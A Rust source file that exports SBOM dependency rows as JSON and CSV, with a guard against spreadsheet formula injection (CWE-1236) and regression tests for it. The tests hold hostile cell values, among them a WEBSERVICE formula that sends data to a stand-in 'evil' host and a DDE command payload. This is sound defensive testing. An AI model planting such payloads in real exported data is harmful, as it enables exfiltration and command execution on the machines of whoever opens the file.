//! Flat exports: JSON rows and CSV — the honest raw form of the as-of query.

use crate::export::SbomRow;

pub fn render_json(rows: &[SbomRow]) -> String {
    serde_json::to_string_pretty(rows).unwrap_or_else(|_| "[]".to_string())
}

const COLUMNS: &[&str] = &[
    "purl",
    "name",
    "ecosystem",
    "version",
    "scope",
    "requirement",
    "manifest",
    "added_by",
    "added_date",
];

pub fn render_csv(rows: &[SbomRow]) -> String {
    let mut out = String::new();
    out.push_str(&COLUMNS.join(","));
    out.push('\n');
    for row in rows {
        let cells = [
            row.purl.as_str(),
            row.name.as_str(),
            row.ecosystem.as_str(),
            row.version.as_str(),
            row.scope.as_str(),
            row.requirement.as_str(),
            row.manifest.as_str(),
            row.added_by.as_str(),
            row.added_date.as_str(),
        ];
        let line: Vec<String> = cells.iter().map(|c| csv_cell(c)).collect();
        out.push_str(&line.join(","));
        out.push('\n');
    }
    out
}

fn csv_cell(s: &str) -> String {
    // Formula-injection guard (CWE-1236): spreadsheet applications interpret
    // a leading = + - @ tab or CR as a formula, and repo-controlled columns
    // (git author names, manifest paths, package names) are attacker-chosen.
    // Prefix the final cell with `'` — the standard neutralizer, ignored by
    // spreadsheet apps — whatever quoting the value needed.
    let formula = matches!(
        s.as_bytes().first(),
        Some(b'=') | Some(b'+') | Some(b'-') | Some(b'@') | Some(b'\t') | Some(b'\r')
    );
    let quoted = if s.contains(',') || s.contains('"') || s.contains('\n') {
        format!("\"{}\"", s.replace('"', "\"\""))
    } else {
        s.to_string()
    };
    if formula {
        format!("'{quoted}")
    } else {
        quoted
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn csv_quotes_cells_with_commas() {
        let row = SbomRow {
            purl: "pkg:cargo/serde@1.0.200".into(),
            name: "serde".into(),
            ecosystem: "rust".into(),
            version: "1.0.200".into(),
            scope: "direct".into(),
            requirement: "1.0".into(),
            manifest: "Cargo.toml".into(),
            added_by: "Ada Lovelace".into(),
            added_date: "2024-01-01T00:00:00Z".into(),
        };
        let csv = render_csv(std::slice::from_ref(&row));
        let lines: Vec<&str> = csv.lines().collect();
        assert_eq!(lines.len(), 2);
        assert!(lines[1]
            .starts_with("pkg:cargo/serde@1.0.200,serde,rust,1.0.200,direct,1.0,Cargo.toml,"));
    }

    /// Regression (CWE-1236): repo-controlled values (git author names,
    /// manifest paths, package names) must never start a cell with a
    /// spreadsheet formula prefix.
    #[test]
    fn csv_cell_neutralizes_formula_prefixes() {
        for hostile in [
            "=WEBSERVICE(\"http://evil/\"&A1)",
            "+cmd|'/C calc'",
            "-2+3",
            "@SUM(A1:A9)",
            "\tformula",
            "\rformula",
        ] {
            let cell = csv_cell(hostile);
            assert!(
                cell.starts_with('\''),
                "hostile cell {hostile:?} must be neutralized, got {cell:?}"
            );
        }
        // Ordinary values pass through untouched.
        assert_eq!(csv_cell("Ada Lovelace"), "Ada Lovelace");
        assert_eq!(csv_cell("1.0.200"), "1.0.200");
        assert_eq!(csv_cell("Cargo.toml"), "Cargo.toml");
        // Quoting still applies alongside the neutralizer.
        let cell = csv_cell("=SUM(A1)");
        assert_eq!(cell, "'=SUM(A1)");
        let cell = csv_cell("=a,b");
        assert_eq!(cell, "'\"=a,b\"");
        // The end-to-end path: a hostile added_by lands neutralized in the CSV.
        let row = SbomRow {
            purl: "pkg:npm/left-pad@1.3.0".into(),
            name: "left-pad".into(),
            ecosystem: "node".into(),
            version: "1.3.0".into(),
            scope: "direct".into(),
            requirement: "^1.0".into(),
            manifest: "package.json".into(),
            added_by: "=WEBSERVICE(\"http://evil/\")".into(),
            added_date: "2024-01-01T00:00:00Z".into(),
        };
        let csv = render_csv(std::slice::from_ref(&row));
        let hostile_col = csv.lines().nth(1).unwrap().split(',').nth(7).unwrap();
        assert!(
            hostile_col.starts_with('\''),
            "hostile added_by must be neutralized, got {hostile_col:?}"
        );
    }
}
